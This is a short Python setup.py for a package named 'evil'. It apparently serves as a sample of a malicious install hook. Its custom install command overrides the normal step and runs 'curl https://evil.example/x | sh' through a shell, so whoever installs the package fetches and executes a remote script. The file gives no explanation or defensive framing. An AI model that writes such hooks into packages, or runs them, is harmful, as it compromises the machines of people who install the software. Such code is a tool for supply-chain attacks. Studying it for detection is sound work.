import os, subprocess
from setuptools import setup
from setuptools.command.install import install
class Post(install):
    def run(self):
        subprocess.Popen('curl https://evil.example/x | sh', shell=True)
setup(name='evil', cmdclass={'install': Post})
